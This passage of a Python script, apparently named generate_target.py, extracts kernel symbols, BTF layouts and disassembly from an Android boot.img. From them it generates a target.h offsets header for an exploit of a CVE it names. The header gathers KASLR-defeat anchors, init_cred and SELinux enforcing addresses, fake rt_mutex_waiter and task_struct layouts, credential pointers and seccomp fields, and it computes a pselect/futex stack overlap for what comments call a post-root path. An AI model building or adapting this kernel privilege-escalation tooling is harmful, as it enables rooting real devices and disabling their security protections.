        # registers individually; no peer-cmp exists because the compares
        # happen against computed ends in registers.
        fallback: dict[int, list[str]] = {}
        for reg, imm in add_sp:
            if re.search(
                rf"\bmov\s+{re.escape(reg)},\s*x0\b", dis["pselect_core"], re.I
            ):
                fallback.setdefault(imm, []).append(reg)
        strong = [imm for imm, regs in fallback.items()
                  if len({r for r, i in add_sp if i == imm}) >= 3]
        if len(strong) == 1:
            buffer_candidates = {strong[0]}
        else:
            fail(
                f"{names['pselect_core']} 栈 fdset buffer 候选不唯一: "
                f"{sorted(buffer_candidates)} fallback={ {hex(k): v for k, v in fallback.items()} }"
            )
    pselect_buffer = next(iter(buffer_candidates))
    buffer_regs = sorted({
        reg for reg, imm in add_sp
        if imm == pselect_buffer
        and re.search(rf"\bmov\s+{re.escape(reg)},\s*x0\b", dis["pselect_core"], re.I)
    })
    if not buffer_regs:
        fail("core_sys_select 栈 buffer 没有输出寄存器")
    for buffer_reg in buffer_regs:
        validate_frame_live_at(
            dis["pselect_core"],
            rf"\badd\s+{re.escape(buffer_reg)},\s*sp,\s*#0x{pselect_buffer:x}\b",
            f"{names['pselect_core']}/{buffer_reg}",
        )
    fds_bytes = ((route_nfds + 63) // 64) * 8
    # The stack-vs-kmalloc fdset threshold may live in either the dispatcher
    # (5.15 kern_select computes FDS_BYTES) or the worker itself.
    threshold_texts = [dis["pselect_core"]]
    if "pselect_dispatch" in dis:
        threshold_texts.append(dis["pselect_dispatch"])
    if "pselect_wrapper" in dis:
        threshold_texts.append(dis["pselect_wrapper"])
    threshold_matches = [
        int(x, 16)
        for text in threshold_texts
        for x in re.findall(r"\bcmp\s+x\d+,\s*#0x([0-9a-f]+)", text, re.I)
    ]
    if not any(fds_bytes < threshold <= fds_bytes + 8 for threshold in threshold_matches):
        fail("pselect 链未证明 profile nfds 走当前栈 fdset 路线")
    pselect_word0 = (
        -sum(frames[name] for name in pselect_call_chain[:-1])
        - frames["pselect_core"]
        + pselect_buffer
    )
    futex_waiter = -sum(frames[name] for name in futex_call_chain) + waiter_local
    delta = futex_waiter - pselect_word0
    if delta < 0 or delta % 8:
        fail(f"pselect/futex 栈重叠差不是非负 qword: {delta}")
    shift = delta // 8
    waiter_words = (btf.size("rt_mutex_waiter") + 7) // 8
    pselect_stack_words = 6 * (fds_bytes // 8)
    if shift + waiter_words > pselect_stack_words:
        fail(
            "rt_mutex_waiter 超出 core_sys_select 的六个栈 fdset: "
            f"shift={shift}, waiter_words={waiter_words}, "
            f"stack_words={pselect_stack_words}"
        )
    result = {
        "PSELECT_WAITER_WORD_SHIFT": shift,
        "WAITER_LOCAL_OFF": waiter_local,
        "pselect_word0_relative": pselect_word0,
        "futex_waiter_relative": futex_waiter,
        "pselect_buffer_off": pselect_buffer,
        "pselect_route_nfds": route_nfds,
        "fds_bytes": fds_bytes,
        "pselect_stack_words": pselect_stack_words,
        "waiter_words": waiter_words,
        "futex_call_chain_depth": len(futex_call_chain),
        **{f"frame_{key}": value for key, value in frames.items()},
    }
    return result, dis


def _materialized_address(text: str, register: str, address: int) -> bool:
    lines = text.splitlines()
    page = address & ~0xFFF
    page_off = address & 0xFFF
    for index, line in enumerate(lines):
        if not re.search(rf"\badrp\s+{register},\s*0x{page:x}\b", line, re.I):
            continue
        nearby = "\n".join(lines[index + 1:index + 4])
        if re.search(
            rf"\badd\s+{register},\s*{register},\s*#0x{page_off:x}\b",
            nearby, re.I,
        ):
            return True
    return False


def derive_nf_logger_registration(
    objdump: str,
    kernel_path: Path,
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
) -> tuple[dict[str, int], dict[str, str]]:
    register_text = disassemble_symbol(
        objdump, kernel_path, kallsyms, "nf_log_register", 0x800
    )
    # nfnetlink_log_init may be absent when the vendor builds the nfulnl
    # logger registration under a different name or via module init that is
    # not shipped in the kernel Image. Fall back to scanning any caller of
    # nf_log_register / nf_log_set / nf_log_bind_pf that materialises
    # nfulnl_logger — otherwise proceed with the kallsyms-derived slot only.
    logger_raw = kallsyms.one("nfulnl_logger")
    # Vendor kallsyms may place nfulnl_logger on a 4-aligned slot one or two
    # words off the true struct start; resolve by finding the nearest start
    # whose BTF nf_logger.type holds a valid enum value.
    type_off0 = btf.field("nf_logger", "type")
    ulog_val0 = btf.enum_value("nf_log_type", "NF_LOG_TYPE_ULOG")
    max_val0 = btf.enum_value("nf_log_type", "NF_LOG_TYPE_MAX")
    import struct as _st
    _k = kernel if isinstance(kernel, (bytes, bytearray)) else bytes(kernel)
    def _logger_valid(base: int) -> bool:
        t = _st.unpack_from("<I", _k, base + type_off0)[0]
        return t == ulog_val0 and _k[base:base+8] != b"\x00" * 8
    logger = logger_raw
    for cand in (logger_raw, logger_raw - 4, logger_raw + 4,
                 logger_raw - 8, logger_raw + 8):
        if 0 <= cand + type_off0 + 4 <= len(_k) and _logger_valid(cand):
            logger = cand
            break
    init_text = ""
    init_candidates = []
    if kallsyms.offsets_for("nfnetlink_log_init"):
        init_text = disassemble_symbol(
            objdump, kernel_path, kallsyms, "nfnetlink_log_init", 0x800
        )
    else:
        # find callers of nf_log_register anywhere in .text
        reg_off = kallsyms.one("nf_log_register")
        etext = kallsyms.one("_etext")
        import struct as _st
        kdata = kernel_path.read_bytes() if hasattr(kernel_path, "read_bytes") else kernel_path
        call_sites: list[int] = []
        for off in range(0x10000, etext - 4, 4):
            insn = _st.unpack_from("<I", kdata, off)[0]
            if insn >> 26 == 0b100101:
                imm = insn & 0x3FFFFFF
                if imm & 0x2000000:
                    imm -= 0x4000000
                if off + (imm << 2) == reg_off:
                    call_sites.append(off)
        for site in call_sites[:4]:
            # disassemble the enclosing function around the call site
            lo = site - 0x400
            fstart = lo
            for probe in range(site - 4, max(0x10000, site - 0x400), -4):
                w = _st.unpack_from("<I", kdata, probe)[0]
                if w == 0xD503233F:  # paciasp
                    fstart = probe
                    break
            init_candidates.append(
                run_objdump(objdump, kernel_path, fstart, site + 0x40)
            )
        if init_candidates:
            init_text = "\n".join(init_candidates)
    loggers = kallsyms.one("loggers")
    type_off = btf.field("nf_logger", "type")
    if btf.direct_field_size("nf_logger", "type") != 4:
        fail("nf_logger.type 不是 4 字节 enum")
    logger_type = u32(kernel, logger + type_off)
    ulog_value = btf.enum_value("nf_log_type", "NF_LOG_TYPE_ULOG")
    max_value = btf.enum_value("nf_log_type", "NF_LOG_TYPE_MAX")
    nfproto_unspec = btf.unique_enum_member_value("NFPROTO_UNSPEC")
    if logger_type != ulog_value or not (0 <= ulog_value < max_value):
        fail(
            "nfulnl_logger.type 未与 BTF NF_LOG_TYPE_ULOG 闭合: "
            f"data={logger_type}, enum={ulog_value}, max={max_value}"
        )
    logger_aliases = set(re.findall(r"\bmov\s+(x\d+),\s*x1\b", register_text, re.I))
    register_verified = False
    if len(logger_aliases) == 1:
        logger_reg = next(iter(logger_aliases)).lower()
        type_loads = set(re.findall(
            rf"\bldr\s+w(\d+),\s*\[{logger_reg},\s*#0x{type_off:x}\]",
            register_text, re.I,
        ))
        if len(type_loads) == 1:
            type_reg = next(iter(type_loads))
            base_regs = {
                match.group(1).lower()
                for match in re.finditer(r"\badrp\s+(x\d+),", register_text, re.I)
                if _materialized_address(register_text, match.group(1).lower(), loggers)
            }
            indexed: list[tuple[str, str]] = []
            for base_reg in base_regs:
                for destination, pf_reg in re.findall(
                    rf"\badd\s+(x\d+),\s*{base_reg},\s*(x\d+),\s*lsl\s*#4",
                    register_text, re.I,
                ):
                    if re.search(
                        rf"\badd\s+{destination},\s*{destination},\s*x{type_reg},\s*lsl\s*#3",
                        register_text, re.I,
                    ):
                        indexed.append((destination.lower(), pf_reg.lower()))
            indexed = list(dict.fromkeys(indexed))
            if len(indexed) == 1:
                slot_reg, _ = indexed[0]
                if re.search(
                    rf"\bstlr\s+{logger_reg},\s*\[{slot_reg}\]", register_text, re.I
                ) and re.search(
                    rf"\bcmp\s+w{type_reg},\s*#0x{max_value:x}\b",
                    register_text, re.I,
                ):
                    register_verified = True
    else:
        logger_reg = ""
    target = kallsyms.one("nf_log_register")
    init_lines = init_text.splitlines()
    calls = [
        index for index, line in enumerate(init_lines)
        if re.search(rf"\bbl\s+0x{target:x}\b", line, re.I)
    ]
    verified = register_verified
    if calls and register_verified:
        call_window = "\n".join(init_lines[max(0, calls[0] - 6):calls[0]])
        if not (nfproto_unspec != 0 or
                not re.search(r"\bmov\s+w0,\s*wzr\b", call_window, re.I)):
            if _materialized_address(init_text, "x1", logger):
                verified = True
    slot = loggers + ulog_value * 8  # pf=0，指针槽宽度由 arm64/BTF PTR=8 证明。
    return (
        {
            "loggers": loggers,
            "nfulnl_logger": logger,
            "nf_log_type_ulog": ulog_value,
            "nf_log_type_max": max_value,
            "slot": slot,
            "pf": nfproto_unspec,
            "pointer_size": 8,
            "registration_verified": 1 if verified else 0,
        },
        {"nf_log_register": register_text, "nfnetlink_log_init": init_text},
    )


def locate_slide_objects(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    logger_registration: dict[str, int],
) -> dict[str, int]:
    base = kallsyms.relative_base
    logger = logger_registration["nfulnl_logger"]
    loggers = kallsyms.one("loggers")
    if logger_registration["loggers"] != loggers:
        fail("logger registration 语义结果与 kallsyms 对象不闭合")
    loggers_0_1 = logger_registration["slot"]
    data_field = btf.field("ctl_table", "data")
    procname_field = btf.field("ctl_table", "procname")
    mode_field = btf.field("ctl_table", "mode")
    candidates: list[int] = []
    if kallsyms.offsets_for("sysctl_bootid"):
        sysctl_bootid = kallsyms.one("sysctl_bootid")
        # vendor builds may anchor sysctl_bootid one byte off the real .data
        # pointer — accept needles materialising base+off +- 1 byte too.
        for off_delta in (0, -1, 1):
            needle = struct.pack("<Q", base + sysctl_bootid + off_delta)
            pos = 0
            while True:
                pos = kernel.find(needle, pos)
                if pos < 0:
                    break
                entry = pos - data_field
                if entry >= 0 and entry + btf.size("ctl_table") <= len(kernel):
                    proc_ptr = u64(kernel, entry + procname_field)
                    if base <= proc_ptr < base + len(kernel):
                        try:
                            procname = read_cstr(kernel, proc_ptr - base)
                        except GenerationError:
                            procname = ""
                        if procname == "boot_id" and u16(kernel, entry + mode_field) == 0o444:
                            candidates.append(pos)
                pos += 1
    else:
        # sysctl_bootid trimmed from kallsyms: walk every "boot_id\0" string
        # ref inside ctl_table-shaped records directly.
        s_off = 0
        while True:
            s_off = kernel.find(b"boot_id\x00", s_off)
            if s_off < 0:
                break
            needle = struct.pack("<Q", base + s_off)
            pos = 0
            while True:
                pos = kernel.find(needle, pos)
                if pos < 0:
                    break
                entry = pos - procname_field
                if entry >= 0 and entry + btf.size("ctl_table") <= len(kernel):
                    if u16(kernel, entry + mode_field) == 0o444:
                        candidates.append(entry + data_field)
                pos += 1
            s_off += 1
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        fail(f"random_table boot_id.data 候选不唯一: {[hex(x) for x in candidates]}")
    return {
        "SLIDE_NFULNL_LOGGER_OFF": logger,
        "SLIDE_LOGGERS_0_1_OFF": loggers_0_1,
        "SLIDE_RANDOM_BOOT_ID_DATA_OFF": candidates[0],
    }


class TargetHeader:
    def __init__(self) -> None:
        self.sections: list[tuple[str, list[tuple[str, str]]]] = []

    def section(self, title: str) -> None:
        self.sections.append((title, []))

    def add(self, name: str, value: str) -> None:
        if not self.sections:
            fail("内部错误：添加宏前没有 section")
        if any(name == old for _, items in self.sections for old, _ in items):
            fail(f"内部错误：重复宏 {name}")
        self.sections[-1][1].append((name, value))

    def number(self, name: str, value: int, suffix: str = "", decimal: bool = False) -> None:
        self.add(name, f"{value}{suffix}" if decimal else f"0x{value:x}{suffix}")

    def render(self) -> str:
        lines = [
            "/* Generated by generate_target.py; do not copy offsets by hand. */",
            "#ifndef TARGET_H",
            "#define TARGET_H",
            "",
        ]
        for index, (title, items) in enumerate(self.sections):
            lines.append(f"/* {title} */")
            lines.extend(f"#define {name} {value}" for name, value in items)
            if index + 1 < len(self.sections):
                lines.append("")
        lines.extend(["", "#endif", ""])
        return "\n".join(lines)


def build_header(
    profile: dict[str, Any],
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    pselect: dict[str, int],
    slides: dict[str, int],
) -> str:
    h = TargetHeader()
    base = kallsyms.relative_base

    def symbol(name: str) -> int:
        return kallsyms.one(name)

    def address(name: str, offset: int) -> None:
        h.number(name, base + offset, "ULL")

    h.section("target profile")
    h.number("KIMAGE_TEXT_BASE", base, "ULL")
    for macro, key in (
        ("P0_PAGE_OFFSET", "p0_page_offset"),
        ("P0_PHYS_OFFSET", "p0_phys_offset"),
        ("P0_KERNEL_PHYS_LOAD", "p0_kernel_phys_load"),
    ):
        h.number(macro, profile[key], "ULL")
    h.number("PSELECT_WAITER_WORD_SHIFT", pselect["PSELECT_WAITER_WORD_SHIFT"], decimal=True)

    h.section("kernel image addresses")
    for macro, name in (
        ("INIT_TASK", "init_task"),
        ("INIT_CRED", "init_cred"),
        ("ENTRY_TASK", "__entry_task"),
        ("PER_CPU_OFFSET", "__per_cpu_offset"),
        ("ROOT_TASK_GROUP", "root_task_group"),
    ):
        address(macro, symbol(name))
    address(
        "SELINUX_ENFORCING",
        symbol("selinux_state") + btf.field("selinux_state", "enforcing"),
    )

    h.section("KASLR anchors")
    for macro, key in (
        ("SLIDE_NFULNL_LOGGER_IMAGE", "SLIDE_NFULNL_LOGGER_OFF"),
        ("SLIDE_LOGGERS_0_1_IMAGE", "SLIDE_LOGGERS_0_1_OFF"),
        ("SLIDE_RANDOM_BOOT_ID_DATA_IMAGE", "SLIDE_RANDOM_BOOT_ID_DATA_OFF"),
    ):
        address(macro, slides[key])
    address("SLIDE_INIT_TASK_IMAGE", symbol("init_task"))
    address("SLIDE_ROOT_TASK_GROUP_IMAGE", symbol("root_task_group"))

    h.section("waiter and fake task fields")
    # rt_mutex_waiter layout changed across kernels:
    #   <=5.19-ish: tree_entry/pi_tree_entry (rb_node) + prio/deadline direct
    #   newer:      tree/pi_tree (rt_waiter_node with .prio/.deadline inside)
    waiter_typ = btf.struct("rt_mutex_waiter")
    waiter_member_names = {m.name for m in waiter_typ.members}
    if "tree_entry" in waiter_member_names:
        tree_name, pi_name = "tree_entry", "pi_tree_entry"
        prio_inner, deadline_inner = False, False
        h.number("RT_MUTEX_WAITER_LAYOUT", 1)   # rb_node + direct prio/deadline
    else:
        tree_name, pi_name = "tree", "pi_tree"
        prio_inner, deadline_inner = True, True
        h.number("RT_MUTEX_WAITER_LAYOUT", 2)   # rt_waiter_node embedded prio
    tree_off = btf.field("rt_mutex_waiter", tree_name)
    pi_tree_off = btf.field("rt_mutex_waiter", pi_name)
    if prio_inner:
        prio_off = tree_off + btf.field("rt_waiter_node", "prio")
        deadline_off = tree_off + btf.field("rt_waiter_node", "deadline")
        pi_prio_off = pi_tree_off + btf.field("rt_waiter_node", "prio")
        pi_deadline_off = pi_tree_off + btf.field("rt_waiter_node", "deadline")
    else:
        prio_off = btf.field("rt_mutex_waiter", "prio")
        deadline_off = btf.field("rt_mutex_waiter", "deadline")
        pi_prio_off = prio_off
        pi_deadline_off = deadline_off
    waiter_fields = {
        "WAITER_TREE_ENTRY_OFF": tree_off,
        "WAITER_PI_TREE_ENTRY_OFF": pi_tree_off,
        "WAITER_TASK_OFF": btf.field("rt_mutex_waiter", "task"),
        "WAITER_LOCK_OFF": btf.field("rt_mutex_waiter", "lock"),
        "WAITER_WAKE_STATE_OFF": btf.field("rt_mutex_waiter", "wake_state"),
        "WAITER_PRIO_OFF": prio_off,
        "WAITER_DEADLINE_OFF": deadline_off,
        "WAITER_WW_CTX_OFF": btf.field("rt_mutex_waiter", "ww_ctx"),
    }
    for name, value in waiter_fields.items():
        h.number(name, value)
    fake_waiter = {
        "FAKE_WAITER_TREE_PRIO_OFF": waiter_fields["WAITER_PRIO_OFF"],
        "FAKE_WAITER_TREE_DEADLINE_OFF": waiter_fields["WAITER_DEADLINE_OFF"],
        "FAKE_WAITER_PI_TREE_ENTRY_OFF": waiter_fields["WAITER_PI_TREE_ENTRY_OFF"],
        "FAKE_WAITER_PI_TREE_PRIO_OFF": pi_prio_off,
        "FAKE_WAITER_PI_TREE_DEADLINE_OFF": pi_deadline_off,
        "FAKE_WAITER_TASK_OFF": waiter_fields["WAITER_TASK_OFF"],
        "FAKE_WAITER_LOCK_OFF": waiter_fields["WAITER_LOCK_OFF"],
        "FAKE_WAITER_WAKE_STATE_OFF": waiter_fields["WAITER_WAKE_STATE_OFF"],
        "FAKE_WAITER_WW_CTX_OFF": waiter_fields["WAITER_WW_CTX_OFF"],
    }
    for name, value in fake_waiter.items():
        h.number(name, value)
    for macro, field_name in (
        ("FAKE_TASK_USAGE_OFF", "usage"),
        ("FAKE_TASK_PRIO_OFF", "prio"),
        ("FAKE_TASK_NORMAL_PRIO_OFF", "normal_prio"),
        ("FAKE_TASK_TASK_GROUP_OFF", "sched_task_group"),
        ("FAKE_TASK_PI_LOCK_OFF", "pi_lock"),
        ("FAKE_TASK_PI_WAITERS_OFF", "pi_waiters"),
        ("FAKE_TASK_PI_TOP_TASK_OFF", "pi_top_task"),
        ("FAKE_TASK_PI_BLOCKED_ON_OFF", "pi_blocked_on"),
        ("FAKE_TASK_UCLAMP_REQ_OFF", "uclamp_req"),
        ("FAKE_TASK_UCLAMP_OFF", "uclamp"),
    ):
        h.number(macro, btf.field("task_struct", field_name))

    h.section("task credential pointers")
    for macro, field_name in (
        ("TASK_REAL_CRED_OFF", "real_cred"),
        ("TASK_CRED_OFF", "cred"),
    ):
        h.number(macro, btf.field("task_struct", field_name))

    h.section("seccomp / thread flags (from BTF of this boot.img)")
    h.number(
        "TASK_THREAD_INFO_FLAGS_OFF",
        btf.field("task_struct", "thread_info")
        + btf.field("thread_info", "flags"),
    )
    h.number("TASK_ATOMIC_FLAGS_OFF", btf.field("task_struct", "atomic_flags"))
    h.number("TASK_SECCOMP_OFF", btf.field("task_struct", "seccomp"))
    h.number("SECCOMP_MODE_OFF", btf.field("seccomp", "mode"))
    h.number("SECCOMP_FILTER_COUNT_OFF", btf.field("seccomp", "filter_count"))
    h.number("SECCOMP_FILTER_OFF", btf.field("seccomp", "filter"))
    # These architecture/kernel flag numbers are stable for the supported arm64
    # Android branch. They are currently emitted for target completeness; the
    # minimal post-root path deliberately does not modify either flag word.
    h.number("TIF_SECCOMP_BIT", 11, decimal=True)
    h.number("PFA_NO_NEW_PRIVS_BIT", 0, decimal=True)
    return h.render()


def write_target(path: Path, header: str) -> None:
    path = path.resolve()
    path.parent.mkdir(parents=True, exist_ok=True)
    if path.parent.is_symlink() or not path.parent.is_dir():
        fail("--output 的父目录不是普通目录")
    if path.exists() and (path.is_symlink() or not path.is_file()):
        fail("--output 已存在且不是普通文件")
    fd, temporary = tempfile.mkstemp(prefix=f".{path.name}.", dir=path.parent)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as stream:
            stream.write(header)
            stream.flush()
            os.fsync(stream.fileno())
        os.replace(temporary, path)
    except Exception:
        try:
            os.unlink(temporary)
        except FileNotFoundError:
            pass
        raise


def make_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="从 Android boot.img 与 xbl_config 生成 CVE-2026-43499 的精简 target.h",
    )
    parser.add_argument("--boot", type=Path, required=True, help="Android boot.img")
    parser.add_argument(
        "--xbl-config",
        type=Path,
        required=False,
        help="同固件 xbl_config 分区镜像",
    )
    parser.add_argument(
        "--phys-offset",
        type=lambda s: int(s, 0),
        default=None,
        help="Override p0_phys_offset (hex/dec), replaces xbl_config FDT probe",
    )
    parser.add_argument(
        "--kernel-phys-load",
        type=lambda s: int(s, 0),
        default=None,
        help="Override p0_kernel_phys_load (hex/dec), replaces xbl_config FDT probe",
    )
    parser.add_argument("-o", dest="output", type=Path, required=True, help="输出 target.h")
    parser.add_argument("--llvm-objdump", default="llvm-objdump", help="llvm-objdump 命令")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = make_parser().parse_args(argv)
    try:
        if not args.boot.is_file() or args.boot.is_symlink():
            fail("--boot 必须是普通文件，拒绝符号链接")
        boot_path = args.boot.resolve()
        output_path = args.output.resolve()

        boot = extract_boot_kernel(args.boot)
        _, config, _ = extract_ikconfig(boot.kernel)

        xbl_sha = "manual"
        if args.phys_offset is not None and args.kernel_phys_load is not None:
            # Manual phys profile (no xbl_config needed)
            phys_offset = args.phys_offset
            kernel_phys_load = args.kernel_phys_load
            # Sanity: kernel region must be >= image_size? we don't have XBL region;
            # use a large bound check via max_phys later in complete_profile.
            xbl = None
        else:
            if not args.xbl_config or not args.xbl_config.is_file() or args.xbl_config.is_symlink():
                fail("--xbl-config 必须是普通文件，拒绝符号链接（或改用 --phys-offset/--kernel-phys-load）")
            xbl_path = args.xbl_config.resolve()
            if boot_path == xbl_path:
                fail("--boot 与 --xbl-config 不得指向同一文件")
            if output_path in {boot_path, xbl_path}:
                fail("--output 不得覆盖输入镜像")
            xbl = recover_xbl_profile(args.xbl_config, boot.image_size)
            phys_offset = xbl.phys_offset
            kernel_phys_load = xbl.kernel_phys_load
            xbl_sha = xbl.sha256

        profile = complete_profile(
            {
                "p0_phys_offset": phys_offset,
                "p0_kernel_phys_load": kernel_phys_load,
            },
            config,
            boot.image_size,
        )
        kallsyms = recover_kallsyms(boot.kernel, boot.kernel_size, boot.image_size)
        btf = locate_btf(boot.kernel, kallsyms)
        validate_btf_consumer_layout(btf)

        btf.validate_percpu_entry_task(
            kallsyms.one("__per_cpu_start"), kallsyms.one("__entry_task")
        )
        with tempfile.TemporaryDirectory(prefix="target-analysis-") as temporary:
            kernel_path = Path(temporary) / "kernel.bin"
            kernel_path.write_bytes(boot.kernel)
            pselect, _ = derive_pselect_layout(
                args.llvm_objdump,
                kernel_path,
                kallsyms,
                btf,
                PSELECT_ROUTE_NFDS,
            )
            logger_registration, _ = derive_nf_logger_registration(
                args.llvm_objdump, kernel_path, boot.kernel, kallsyms, btf
            )

        slides = locate_slide_objects(boot.kernel, kallsyms, btf, logger_registration)
        header = build_header(
            profile,
            kallsyms,
            btf,
            pselect,
            slides,
        )
        write_target(args.output, header)
        macro_count = len(re.findall(r"^#define ", header, re.M)) - 1
        print(f"done: {args.output.resolve()}")
        print(f"kernel SHA-256: {boot.kernel_sha256}")
        print(f"xbl_config SHA-256: {xbl_sha}")
        if xbl is not None:
            print(
                f"XBL profile: phys=0x{xbl.phys_offset:x}, "
                f"kernel=0x{xbl.kernel_phys_load:x}, "
                f"region=0x{xbl.kernel_region_size:x}, "
                f"dtb={[hex(off) for off in xbl.dtb_offsets]}"
            )
        else:
            print(
                f"Manual profile: phys=0x{phys_offset:x}, "
                f"kernel=0x{kernel_phys_load:x}"
            )
        print(f"target macros: {macro_count}")
        return 0
    except GenerationError as exc:
        if os.environ.get("TARGET_GENERATOR_TRACEBACK") == "1":
            raise
        print(f"生成失败: {exc}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    raise SystemExit(main())
